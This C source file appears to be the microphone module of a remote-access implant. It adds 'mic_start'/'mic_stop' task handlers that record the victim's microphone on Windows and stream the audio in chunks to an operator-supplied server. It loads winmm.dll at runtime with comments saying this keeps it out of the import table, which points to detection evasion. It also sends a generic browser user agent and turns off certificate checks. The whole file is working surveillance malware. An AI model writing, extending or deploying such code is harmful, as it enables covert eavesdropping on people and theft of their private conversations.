#include "zerin.h"
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <stdint.h>

#ifdef _WIN32

#include <windows.h>
#include <mmsystem.h>
#include <winhttp.h>

/* ── Runtime-loaded winmm.dll (keep out of IAT) ───────────────────── */

typedef MMRESULT (WINAPI *PFN_waveInOpen)(LPHWAVEIN,UINT,LPCWAVEFORMATEX,DWORD_PTR,DWORD_PTR,DWORD);
typedef MMRESULT (WINAPI *PFN_waveInStart)(HWAVEIN);
typedef MMRESULT (WINAPI *PFN_waveInStop)(HWAVEIN);
typedef MMRESULT (WINAPI *PFN_waveInReset)(HWAVEIN);
typedef MMRESULT (WINAPI *PFN_waveInClose)(HWAVEIN);
typedef MMRESULT (WINAPI *PFN_waveInPrepareHeader)(HWAVEIN,LPWAVEHDR,UINT);
typedef MMRESULT (WINAPI *PFN_waveInUnprepareHeader)(HWAVEIN,LPWAVEHDR,UINT);
typedef MMRESULT (WINAPI *PFN_waveInAddBuffer)(HWAVEIN,LPWAVEHDR,UINT);

static HMODULE g_winmm;
static PFN_waveInOpen pfn_waveInOpen;
static PFN_waveInStart pfn_waveInStart;
static PFN_waveInStop pfn_waveInStop;
static PFN_waveInReset pfn_waveInReset;
static PFN_waveInClose pfn_waveInClose;
static PFN_waveInPrepareHeader pfn_waveInPrepareHeader;
static PFN_waveInUnprepareHeader pfn_waveInUnprepareHeader;
static PFN_waveInAddBuffer pfn_waveInAddBuffer;

static int load_winmm(void) {
    if (g_winmm) return 0;
    g_winmm = LoadLibraryA("winmm.dll");
    if (!g_winmm) return -1;
    pfn_waveInOpen = (PFN_waveInOpen)GetProcAddress(g_winmm, "waveInOpen");
    pfn_waveInStart = (PFN_waveInStart)GetProcAddress(g_winmm, "waveInStart");
    pfn_waveInStop = (PFN_waveInStop)GetProcAddress(g_winmm, "waveInStop");
    pfn_waveInReset = (PFN_waveInReset)GetProcAddress(g_winmm, "waveInReset");
    pfn_waveInClose = (PFN_waveInClose)GetProcAddress(g_winmm, "waveInClose");
    pfn_waveInPrepareHeader = (PFN_waveInPrepareHeader)GetProcAddress(g_winmm, "waveInPrepareHeader");
    pfn_waveInUnprepareHeader = (PFN_waveInUnprepareHeader)GetProcAddress(g_winmm, "waveInUnprepareHeader");
    pfn_waveInAddBuffer = (PFN_waveInAddBuffer)GetProcAddress(g_winmm, "waveInAddBuffer");
    return (pfn_waveInOpen && pfn_waveInStart && pfn_waveInStop && pfn_waveInReset &&
            pfn_waveInClose && pfn_waveInPrepareHeader && pfn_waveInUnprepareHeader &&
            pfn_waveInAddBuffer) ? 0 : -1;
}

/* ── Configuration ─────────────────────────────────────────────────── */

#define MIC_SAMPLE_RATE    16000
#define MIC_BITS_PER_SAMPLE 16
#define MIC_CHANNELS        1
#define MIC_NUM_BUFFERS     4
#define MIC_BUFFER_MS       250
/* 16kHz * 16bit * 1ch * 0.25s = 8000 bytes per buffer */
#define MIC_BUFFER_SIZE     (MIC_SAMPLE_RATE * (MIC_BITS_PER_SAMPLE / 8) * MIC_CHANNELS * MIC_BUFFER_MS / 1000)

/* ── URL parsing (local copy) ──────────────────────────────────────── */

static int mic_to_wide(const char *src, wchar_t *dst, size_t dst_chars) {
    return MultiByteToWideChar(CP_UTF8, 0, src, -1, dst, (int)dst_chars);
}

static int mic_parse_url(const char *url, wchar_t *host, size_t host_chars,
                         INTERNET_PORT *port, int *use_tls, wchar_t *path, size_t path_chars) {
    *use_tls = 0;
    *port = 443;
    const char *p = url;
    if (strncmp(p, "https://", 8) == 0) { *use_tls = 1; *port = 443; p += 8; }
    else if (strncmp(p, "http://", 7) == 0) { *use_tls = 0; *port = 80; p += 7; }
    else return -1;

    const char *slash = strchr(p, '/');
    const char *colon = strchr(p, ':');
    char host_buf[512];
    if (colon && (!slash || colon < slash)) {
        size_t hlen = (size_t)(colon - p);
        if (hlen >= sizeof(host_buf)) return -1;
        memcpy(host_buf, p, hlen); host_buf[hlen] = '\0';
        *port = (INTERNET_PORT)atoi(colon + 1);
    } else if (slash) {
        size_t hlen = (size_t)(slash - p);
        if (hlen >= sizeof(host_buf)) return -1;
        memcpy(host_buf, p, hlen); host_buf[hlen] = '\0';
    } else {
        size_t hlen = strlen(p);
        if (hlen >= sizeof(host_buf)) return -1;
        memcpy(host_buf, p, hlen); host_buf[hlen] = '\0';
    }
    mic_to_wide(host_buf, host, host_chars);
    if (slash) mic_to_wide(slash, path, path_chars);
    else { path[0] = L'/'; path[1] = L'\0'; }
    return 0;
}

/* ── Microphone state ──────────────────────────────────────────────── */

typedef struct {
    char          token[256];
    char          server_url[1024];
    char          user_agent[256];
    volatile LONG running;
    HWAVEIN       hWaveIn;
    WAVEHDR       headers[MIC_NUM_BUFFERS];
    uint8_t       buffers[MIC_NUM_BUFFERS][MIC_BUFFER_SIZE];
    HANDLE        data_ready;
    HINTERNET     session;
    HINTERNET     connect;
    wchar_t       host[512];
    INTERNET_PORT port;
    int           use_tls;
    uint64_t      chunk_number;
} mic_state_t;

static mic_state_t *g_mic = NULL;
static HANDLE g_mic_thread = NULL;

/* ── waveIn callback ──────────────────────────────────────────────── */

static void CALLBACK mic_wave_callback(HWAVEIN hwi, UINT uMsg, DWORD_PTR dwInstance,
                                        DWORD_PTR dwParam1, DWORD_PTR dwParam2) {
    (void)hwi; (void)dwParam2;
    mic_state_t *st = (mic_state_t *)dwInstance;
    if (uMsg == WIM_DATA && st) {
        SetEvent(st->data_ready);
    }
}

/* ── POST audio chunk to server ───────────────────────────────────── */

static int mic_post_chunk(mic_state_t *st, const uint8_t *pcm, size_t pcm_len) {
    /* Body: [4:token_len][token][8:chunk_num][2:sr][1:bps][1:ch][4:pcm_len][pcm] */
    uint32_t token_len = (uint32_t)strlen(st->token);
    size_t body_len = 4 + token_len + 8 + 2 + 1 + 1 + 4 + pcm_len;
    uint8_t *body = (uint8_t *)malloc(body_len);
    if (!body) return -1;

    size_t off = 0;
    memcpy(body + off, &token_len, 4); off += 4;
    memcpy(body + off, st->token, token_len); off += token_len;
    memcpy(body + off, &st->chunk_number, 8); off += 8;
    uint16_t sr = MIC_SAMPLE_RATE;
    memcpy(body + off, &sr, 2); off += 2;
    body[off++] = MIC_BITS_PER_SAMPLE;
    body[off++] = MIC_CHANNELS;
    uint32_t plen = (uint32_t)pcm_len;
    memcpy(body + off, &plen, 4); off += 4;
    memcpy(body + off, pcm, pcm_len); off += pcm_len;

    wchar_t path[] = L"/api/mic/frame";
    DWORD flags = st->use_tls ? (WINHTTP_FLAG_SECURE | WINHTTP_FLAG_BYPASS_PROXY_CACHE) : 0;
    HINTERNET hReq = WinHttpOpenRequest(st->connect, L"POST", path, NULL,
                                         WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    int ok = 0;
    if (hReq) {
        if (st->use_tls) {
            DWORD sec_flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                              SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                              SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                              SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
            WinHttpSetOption(hReq, WINHTTP_OPTION_SECURITY_FLAGS, &sec_flags, sizeof(sec_flags));
        }
        wchar_t hdrs[] = L"Content-Type: application/octet-stream\r\n";
        if (WinHttpSendRequest(hReq, hdrs, (DWORD)-1, body, (DWORD)body_len, (DWORD)body_len, 0)) {
            if (WinHttpReceiveResponse(hReq, NULL)) {
                ok = 1;
            }
        }
        WinHttpCloseHandle(hReq);
    }

    free(body);
    st->chunk_number++;
    return ok ? 0 : -1;
}

/* ── Capture thread ────────────────────────────────────────────────── */

static DWORD WINAPI mic_capture_thread(LPVOID param) {
    mic_state_t *st = (mic_state_t *)param;

    /* Init WinHTTP */
    wchar_t ua_wide[256];
    mic_to_wide(st->user_agent, ua_wide, 256);
    st->session = WinHttpOpen(ua_wide, WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                              WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!st->session) goto cleanup;

    wchar_t path_buf[512];
    mic_parse_url(st->server_url, st->host, 512, &st->port, &st->use_tls, path_buf, 512);
    st->connect = WinHttpConnect(st->session, st->host, st->port, 0);
    if (!st->connect) goto cleanup;

    /* Load winmm.dll at runtime (not in IAT) */
    if (load_winmm() != 0) goto cleanup;

    /* Open waveIn device */
    WAVEFORMATEX wfx;
    memset(&wfx, 0, sizeof(wfx));
    wfx.wFormatTag = WAVE_FORMAT_PCM;
    wfx.nChannels = MIC_CHANNELS;
    wfx.nSamplesPerSec = MIC_SAMPLE_RATE;
    wfx.wBitsPerSample = MIC_BITS_PER_SAMPLE;
    wfx.nBlockAlign = wfx.nChannels * wfx.wBitsPerSample / 8;
    wfx.nAvgBytesPerSec = wfx.nSamplesPerSec * wfx.nBlockAlign;

    MMRESULT mr = pfn_waveInOpen(&st->hWaveIn, WAVE_MAPPER, &wfx,
                                  (DWORD_PTR)mic_wave_callback, (DWORD_PTR)st,
                                  CALLBACK_FUNCTION);
    if (mr != MMSYSERR_NOERROR) goto cleanup;

    /* Prepare and add buffers */
    for (int i = 0; i < MIC_NUM_BUFFERS; i++) {
        memset(&st->headers[i], 0, sizeof(WAVEHDR));
        st->headers[i].lpData = (LPSTR)st->buffers[i];
        st->headers[i].dwBufferLength = MIC_BUFFER_SIZE;
        pfn_waveInPrepareHeader(st->hWaveIn, &st->headers[i], sizeof(WAVEHDR));
        pfn_waveInAddBuffer(st->hWaveIn, &st->headers[i], sizeof(WAVEHDR));
    }

    /* Start recording */
    pfn_waveInStart(st->hWaveIn);

    /* Main loop: wait for buffers to fill, POST them, re-queue */
    while (InterlockedCompareExchange(&st->running, 1, 1) == 1) {
        DWORD wait = WaitForSingleObject(st->data_ready, 500);
        if (wait == WAIT_TIMEOUT) continue;

        for (int i = 0; i < MIC_NUM_BUFFERS; i++) {
            if (st->headers[i].dwFlags & WHDR_DONE) {
                if (st->headers[i].dwBytesRecorded > 0) {
                    mic_post_chunk(st, st->buffers[i], st->headers[i].dwBytesRecorded);
                }
                /* Re-queue buffer */
                st->headers[i].dwFlags &= ~WHDR_DONE;
                st->headers[i].dwBytesRecorded = 0;
                pfn_waveInAddBuffer(st->hWaveIn, &st->headers[i], sizeof(WAVEHDR));
            }
        }
    }

    /* Stop and cleanup waveIn */
    pfn_waveInStop(st->hWaveIn);
    pfn_waveInReset(st->hWaveIn);
    for (int i = 0; i < MIC_NUM_BUFFERS; i++) {
        pfn_waveInUnprepareHeader(st->hWaveIn, &st->headers[i], sizeof(WAVEHDR));
    }
    pfn_waveInClose(st->hWaveIn);
    st->hWaveIn = NULL;

cleanup:
    if (st->connect) WinHttpCloseHandle(st->connect);
    if (st->session) WinHttpCloseHandle(st->session);
    return 0;
}

/* ── Command handlers ──────────────────────────────────────────────── */

int cmd_mic_start(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;

    if (task->num_args < 2) {
        result->success = 0;
        result->error_code = -1;
        result->error_message = _strdup("mic_start requires token and url args");
        return -1;
    }

    /* Stop any existing session */
    if (g_mic) {
        InterlockedExchange(&g_mic->running, 0);
        if (g_mic_thread) {
            WaitForSingleObject(g_mic_thread, 5000);
            CloseHandle(g_mic_thread);
            g_mic_thread = NULL;
        }
        CloseHandle(g_mic->data_ready);
        free(g_mic);
        g_mic = NULL;
    }

    mic_state_t *st = (mic_state_t *)calloc(1, sizeof(mic_state_t));
    if (!st) {
        result->success = 0;
        result->error_code = -1;
        result->error_message = _strdup("out of memory");
        return -1;
    }

    strncpy(st->token, task->args[0], sizeof(st->token) - 1);
    strncpy(st->server_url, task->args[1], sizeof(st->server_url) - 1);
    strncpy(st->user_agent, "Mozilla/5.0", sizeof(st->user_agent) - 1);
    st->running = 1;
    st->chunk_number = 0;
    st->data_ready = CreateEvent(NULL, FALSE, FALSE, NULL);

    g_mic = st;
    g_mic_thread = CreateThread(NULL, 0, mic_capture_thread, st, 0, NULL);

    if (!g_mic_thread) {
        CloseHandle(st->data_ready);
        free(st);
        g_mic = NULL;
        result->success = 0;
        result->error_code = -1;
        result->error_message = _strdup("failed to create mic thread");
        return -1;
    }

    result->success = 1;
    result->output = _strdup("mic started");
    return 0;
}

int cmd_mic_stop(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;

    if (!g_mic) {
        result->success = 1;
        result->output = _strdup("no mic session active");
        return 0;
    }

    InterlockedExchange(&g_mic->running, 0);
    if (g_mic_thread) {
        WaitForSingleObject(g_mic_thread, 5000);
        CloseHandle(g_mic_thread);
        g_mic_thread = NULL;
    }
    CloseHandle(g_mic->data_ready);
    free(g_mic);
    g_mic = NULL;

    result->success = 1;
    result->output = _strdup("mic stopped");
    return 0;
}

#else /* !_WIN32 */

int cmd_mic_start(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;
    result->success = 0;
    result->error_code = -1;
    result->error_message = _strdup("microphone not supported on this platform");
    return -1;
}

int cmd_mic_stop(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;
    result->success = 0;
    result->error_code = -1;
    result->error_message = _strdup("microphone not supported on this platform");
    return -1;
}

#endif /* _WIN32 */
